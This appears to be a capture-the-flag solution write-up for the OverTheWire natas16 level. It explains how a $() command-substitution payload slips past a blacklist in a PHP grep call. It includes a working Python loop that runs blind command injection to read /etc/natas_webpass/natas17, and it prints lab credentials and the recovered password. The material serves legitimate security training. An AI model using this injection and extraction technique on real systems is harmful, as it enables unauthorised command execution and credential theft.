INSTRUCTION:

http://natas16.natas.labs.overthewire.org
username: natas16   password: WaIHEacj63wnNIBROHeqi3p9t0m5nhmh
Back to the word-search box (like natas9/10), but with even more filtering. "View sourcecode" available. Goal: natas17 password.

SOLUTION:

source: the command is
  passthru("grep -i \"$key\" dictionary.txt");
and they now block a big set of characters: ; | & ` ' " etc (via preg_match("/[;|&`\\'\"]/")). so no chaining, no quotes. BUT they forgot $( ), so i can still use command SUBSTITUTION inside their double-quoted grep.

idea (blind, boolean again): pick a word i KNOW is in the dictionary, like "hello". then prefix it with a $(...) that only produces output when my password guess is right:
  needle = $(grep ^a.* /etc/natas_webpass/natas17)hello
the shell runs the inner grep first:
- if natas17's password does NOT start with "a", inner grep prints nothing, so the outer command is grep -i "hello" dictionary.txt -> "hello" SHOWS UP in results.
- if it DOES start with "a", inner grep prints the password, so the outer becomes grep -i "<password>hello" -> matches nothing -> "hello" is MISSING.

so: "hello disappeared" == "this character is correct". i loop over [a-zA-Z0-9], extend the known prefix one char at a time. a small python loop does it:

  import requests, string
  from requests.auth import HTTPBasicAuth
  known=""
  while True:
      for c in string.ascii_letters+string.digits:
          p={"needle":"$(grep -E ^%s%s.* /etc/natas_webpass/natas17)hello"%(known,c)}
          r=requests.get("http://natas16.natas.labs.overthewire.org",params=p,
                         auth=HTTPBasicAuth("natas16","WaIHEacj63wnNIBROHeqi3p9t0m5nhmh"))
          if "hello" not in r.text:        # hello vanished -> char correct
              known+=c; print(known); break
      else:
          break
  print("PASSWORD:",known)

it grinds out:
8Ps3H0GWbn5rd9S7GmAdgQNdkhPkq9cw

password for natas17:
8Ps3H0GWbn5rd9S7GmAdgQNdkhPkq9cw

KNOWLEDGE:

this is blind command injection through command substitution: $(cmd) (or `cmd`) runs cmd and pastes its output into the surrounding command. even with quotes and metacharacters blacklisted, one missed construct ($()) is enough. by choosing a sentinel word that appears or disappears depending on the injected grep, you build a true/false oracle and extract the secret char by char, same boolean-search idea as the blind SQLi levels, just over a shell instead of a database.
